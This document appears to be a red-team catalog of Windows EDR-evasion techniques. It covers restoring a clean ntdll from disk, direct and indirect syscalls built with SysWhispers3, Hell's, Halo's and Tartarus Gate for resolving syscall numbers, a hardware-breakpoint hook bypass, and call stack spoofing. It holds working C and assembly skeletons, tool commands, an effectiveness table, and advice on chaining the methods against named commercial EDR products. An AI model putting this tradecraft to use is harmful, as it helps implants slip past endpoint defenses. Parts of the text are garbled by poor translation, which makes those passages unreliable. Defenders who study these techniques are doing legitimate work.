# Unhook / Direct / Indirect syscall Techniques Catalog

> Authorized red teaming / adversarial exercises / proprietary product testing only. Unauthorized use is prohibited.

This document summarizes current mainstream "bypass user-mode hook" techniques, ranging from the classic unhook method to the latest hardware breakpoint Blindside. All techniques are cross-referenced with MITRE ATT&CK T1562.001 / T1027 / T1055 to facilitate reporting output.

## 1. Peruns Fart / Fresh Ntdll from disk

### Principle

EDR hooks reside entirely within **ntdll.dll in the current process memory**. The `C:\Windows\System32\ntdll.dll` on disk is clean.
Therefore, simply remapping the disk ntdll into the current process and overwriting the `.text` segment in memory effectively erases the hook.
```text
Current process ntdll.dll (RWX)
  ┌─────────────────────────┐
  │ .text (Ham EDR hook jmp) │ ◄── Clean it with a disk. .text Overwrite
  └─────────────────────────┘
        ▲
        │ NtMapViewOfSection(disk_ntdll)
        │
  Disk C:\Windows\System32\ntdll.dll  ← Clean.
```
### Key Implementation Points
```c
// Steps：
// 1. CreateFileW("\\Device\\HarddiskVolumeX\\Windows\\System32\\ntdll.dll")  // Use primary path to monitor.
// 2. NtCreateSection (SEC_IMAGE)
// 3. NtMapViewOfSection To a new address
// 4. Find a new address. .text Paragraph
// 5. NtProtectVirtualMemory Put Current ntdll .text Change RW
// 6. memcpy Overwrite
// 7. NtProtectVirtualMemory Revert to RX
```
### Note

- `NtProtectVirtualMemory` itself may be hooked → potential chain issue. Solution: First invoke `NtProtectVirtualMemory` via a **direct syscall**.
- Modern EDRs monitor W operations on ntdll memory performed by `NtProtectVirtualMemory`; an ETW patch must be applied accordingly.
- Peruns Fart will generate events `KERNEL_MODULE_LOAD` and `PROTECTVM` under ETW-TI — always patch ETW first.

## 2. Direct Syscall (Direct Syscall)

### Principle

Do not call exported functions from ntdll; instead, write a syscall stub yourself:
```asm
NtAllocateVirtualMemory:
    mov r10, rcx
    mov eax, 0x18      ; SSN (Win11 24H2 Value above, different from version)
    syscall
    ret
```
The `syscall` instruction jumps directly from user mode to the kernel SSDT, bypassing any user-mode hooks.

### Usage of SysWhispers3
```powershell
git clone https://github.com/klezVirus/SysWhispers3
cd SysWhispers3
python3 syswhispers.py --preset all --action edit -o syscalls
```
Output:
```text
syscalls.h    - Function Declaration
syscalls.c    - C Rubber Code
syscalls.asm  - MASM Compilation stub
syscallsstubs.std.x64.asm  - Standard Direct syscall
```
In Visual Studio:
```text
1. - Put it on. .asm Add Item, Enable MASM (Custom Build Tool)
2. include syscalls.h
3. Call Sw3NtAllocateVirtualMemory(...) Replace Original NtAllocateVirtualMemory
```
### Minimum Direct syscall to NtCreateFile (C Skeleton)
```c
// syscalls.asm（Selected）
// Sw3NtCreateFile PROC
//     mov [rsp +8], rcx
//     mov [rsp+16], rdx
//     mov [rsp+24], r8
//     mov [rsp+32], r9
//     sub rsp, 28h
//     mov ecx, 0x55           ; function hash (Dynamic Resolution SSN)
//     call Sw3GetSyscallNumber
//     add rsp, 28h
//     mov rcx, [rsp+8]
//     mov rdx, [rsp+16]
//     mov r8,  [rsp+24]
//     mov r9,  [rsp+32]
//     mov r10, rcx
//     syscall
//     ret
// Sw3NtCreateFile ENDP

#include <windows.h>
#include "syscalls.h"

int main(void) {
    HANDLE hFile = NULL;
    OBJECT_ATTRIBUTES oa;
    UNICODE_STRING uName;
    IO_STATUS_BLOCK iosb;
    WCHAR path[] = L"\\??\\C:\\Windows\\Temp\\edr_test.bin";

    uName.Buffer = path;
    uName.Length = (USHORT)(wcslen(path) * sizeof(WCHAR));
    uName.MaximumLength = uName.Length + sizeof(WCHAR);

    InitializeObjectAttributes(&oa, &uName, OBJ_CASE_INSENSITIVE, NULL, NULL);

    NTSTATUS st = Sw3NtCreateFile(
        &hFile,
        FILE_GENERIC_WRITE,
        &oa,
        &iosb,
        NULL,
        FILE_ATTRIBUTE_NORMAL,
        0,
        FILE_OVERWRITE_IF,
        FILE_SYNCHRONOUS_IO_NONALERT,
        NULL,
        0
    );

    if (st >= 0) {
        // Write byte a few byte
        Sw3NtClose(hFile);
        return 0;
    }
    return (int)st;
}
```
### Disadvantages

- The `syscall` instruction resides in the implant's own `.text` segment (not within `ntdll`) → kernel-mode telemetry can easily detect "syscall from non-ntdll address"
- This is why indirect syscalls are used

## 3. Indirect Syscall

### Principle

The `syscall` instruction still originates from `ntdll.dll` (a legitimate address), but we control the SSN and return address ourselves:
```text
implant Code：
    mov r10, rcx
    mov eax, <SSN>
    jmp [<ntdll One of them. syscall;ret gadget Chile>]   ; No, it's not. syscall Yes. implant Lee.
```
The gadget that jumps to is typically the two-byte sequence `syscall; ret` at the end of an `Nt*` function. The RIP seen by a kernel-mode ETW provider is an address in ntdll, which conforms to legitimate behavior patterns.

### SysWhispers3 indirect mode
```powershell
python3 syswhispers.py --preset all --action edit --mode jumper -o syscalls
# --mode jumper            => indirect syscall
# --mode jumper_randomized => Random jmp Target reduced signature
```
Generated stub:
```asm
Sw3NtAllocateVirtualMemory PROC
    mov [rsp+8], rcx
    ...
    mov ecx, 0x18                  ; function hash
    call Sw3GetSyscallNumber       ; Back SSN -> eax
    call Sw3GetSyscallAddress      ; Back ntdll Medium syscall;ret Address -> rbx
    ...
    mov r10, rcx
    jmp rbx                        ; Jump to ntdll Legal within syscall Command
Sw3NtAllocateVirtualMemory ENDP
```
## 4. Hell's Gate / Halo's Gate / Tartarus Gate

These three approaches address the evolution of "SSN dynamic parsing."

### Hell's Gate

- Assumes `ntdll` is not hooked.
- At implant startup, iterates through the `Nt*` exports in `ntdll`, extracting the SSN from the first 4 bytes (`mov eax, <SSN>`).
- **Pros**: Does not hardcode the SSN; works across Windows versions.
- **Cons**: Extraction fails if `ntdll` has been hooked (the first byte becomes `jmp`).

### Halo's Gate

- Fixes the hooking issue in Hell's Gate.
- If a function is detected as being hooked (not a standard prologue), it **scans up or down ±N functions**.
- Leverages the fact that SSNs for `Nt*` functions in `ntdll` are continuously incrementing to infer the SSN of the hooked function from its neighbors.
```text
Normal：
  NtAllocateVirtualMemory  SSN = 0x18
  NtQueryInformationProcess SSN = 0x19
  NtProtectVirtualMemory    SSN = 0x50

If NtAllocateVirtualMemory By hook I can't see it. SSN，Look at the neighbors.：
  Previous Not hook Export SSN = 0x17
  Next hook Export SSN = 0x19
  → NtAllocateVirtualMemory SSN = 0x18
```
### Tartarus Gate

- Further process the advanced hook where **Hook modifies SSN but preserves the syscall instruction**
- Simultaneously verify the addresses of SSN and `syscall;ret` gadgets
- Combining all three provides the most stable foundation for indirect syscalls

### Reference implementation location (after bootstrapping git clone)
```text
Hell's Gate:    am0nsec/HellsGate
Halo's Gate:    am0nsec/HellsGate (Ham fallback Logical) / SafeBreach-Labs/HalosGate-PoC
Tartarus Gate:  trickster0/TartarusGate
SysWhispers3:   It's a three-way.
```
## 5. Hardware Breakpoint Blindside

### Principle

Set a hardware breakpoint on the entry of the EDR hook trampoline using debug registers `DR0-DR3`. Configure the VEH (Vectored Exception Handler) to modify RIP **directly** to the location immediately following the hook trampoline upon breakpoint hit, thereby bypassing the EDR detection code and landing in the actual syscall segment of ntdll.

### Advantages

- No modification of ntdll memory required (no `NtProtectVirtualMemory` alerts)
- No unhook needed (the hook remains active, but is simply bypassed)
- ETW-TI cannot detect memory modifications

### Implementation Skeleton
```c
// 1. AddVectoredExceptionHandler
// 2. ♪ Every time I get ♪ hook Function Entry Setup DR0..DR3 (Most 4 One, cooperate. single-step rotate)
// 3. SetThreadContext(thread, &ctx) Write DRx
// 4. When? EDR hook trampoline Trigger hardware breakpoint -> VEH Take over.
// 5. VEH - Put it on. EXCEPTION_POINTERS->ContextRecord->Rip Change to ntdll Legal syscall;ret
// 6. ContinueExecution

LONG CALLBACK Blindside(EXCEPTION_POINTERS* ep) {
    if (ep->ExceptionRecord->ExceptionCode == EXCEPTION_SINGLE_STEP) {
        DWORD64 rip = ep->ContextRecord->Rip;
        if (rip == g_hookedNtAllocVM) {
            // SSN Already. eax；R10 = RCX；Jump to ntdll It's... syscall;ret
            ep->ContextRecord->Rip = (DWORD64)g_syscallGadget;
            return EXCEPTION_CONTINUE_EXECUTION;
        }
    }
    return EXCEPTION_CONTINUE_SEARCH;
}
```
### Limits

- Each thread has an independent DRx; multi-threaded scenarios require separate configuration per thread.
- Some EDRs hook `NtSetContextThread` / `NtGetContextThread`; you must bypass them using the preceding techniques first.
- Win11 22H2+ introduces HVCI and other anti-debugging mitigations that may interfere.

## 6. Call Stack Spoofing

### Problem

Modern EDRs invoke `RtlCaptureStackBackTrace` at the entry of syscalls such as `NtAllocateVirtualMemory` / `NtCreateThreadEx` to capture the complete call stack for reporting. The implant's stack will contain **non-image-backed memory** frames, resulting in high-confidence alerts.

### Solution A: CallStackSpoofer (William Burgess)

Implementation approach:

1. Swap the current thread's stack with a forged legitimate stack before the syscall.
2. Fill the forged stack frames with a fully valid return chain such as `kernel32!BaseThreadInitThunk → ntdll!RtlUserThreadStart`.
3. Swap back to the real stack after the syscall returns.

### Solution B: SilentMoonwalk

More aggressive; uses a desynchronized stack:
```text
Implementation process：
  implant Code  →  Custom trampoline (Modify RSP / RBP / Stack Contents)
                ↓
                syscall (RtlCaptureStackBackTrace I saw the fake inn.)
                ↓
                trampoline Revert → Go on. implant Code
```
The key is unwinding: guiding `RtlVirtualUnwind` into a forged `RUNTIME_FUNCTION` / `UNWIND_INFO` chain.

### Practical OPSEC Recommendations

- The combination of call stack spoofing + indirect syscall + ETW patching is currently the most reliable approach against CrowdStrike and SentinelOne.
- Spoofing must also occur during the sleep phase; spoofing alone at execution time is insufficient (EDR agents regularly sample).

## 7. Technology Selection Comparison Table

| Technology | Target | Complexity | Current Effectiveness | ATT&CK |
|------|------|--------|------------|-------|
| Peruns Fart | User-mode hook | Low | Medium (Easily caught by ETW) | T1562.001 |
| Direct syscall (SysWhispers) | User-mode hook | Low | Low-Medium (Kernel checks RIP in implant) | T1106 / T1562.001 |
| Indirect syscall (jumper) | User-mode hook + kernel RIP detection | Medium | Medium-High | T1106 |
| Hell's / Halo's / Tartarus | SSN parsing | Medium | High (Infrastructure) | T1027 |
| HWBP Blindside | Hook + No write operations | High | High | T1562.001 |
| CallStackSpoofer / SilentMoonwalk | Call stack telemetry | High | High | T1564 |

Recommended chain in practice: **Halo's Gate + indirect syscall + CallStackSpoofer + ETW patch**.

## References

- SysWhispers3: <https://github.com/klezVirus/SysWhispers3>
- Hell's Gate / Halo's Gate POC: <https://github.com/am0nsec/HellsGate>, <https://github.com/SafeBreach-Labs/HalosGate-PoC>
- Tartarus Gate: <https://github.com/trickster0/TartarusGate>
- CallStackSpoofer: <https://github.com/WithSecureLabs/CallStackSpoofer>
- SilentMoonwalk: <https://github.com/klezVirus/SilentMoonwalk>
- Blindside (hardware breakpoint): <https://www.cyberark.com/resources/threat-research-blog/blindside-a-new-technique-for-edr-evasion-with-hardware-breakpoints>
- MITRE T1562.001: <https://attack.mitre.org/techniques/T1562/001/>

## Route Callback

Unhooking is only half the battle; the other half is telemetry blinding: see `references/telemetry-blinding.md`.
